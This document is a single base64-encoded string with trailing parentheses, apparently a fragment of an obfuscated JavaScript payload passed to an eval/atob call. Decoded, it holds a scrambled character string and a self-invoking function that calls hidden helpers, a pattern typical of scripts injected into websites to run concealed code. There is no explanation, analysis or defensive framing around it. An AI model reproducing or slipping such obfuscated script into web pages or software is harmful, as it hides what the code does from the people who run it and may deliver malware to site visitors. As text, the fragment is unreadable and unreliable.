RV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
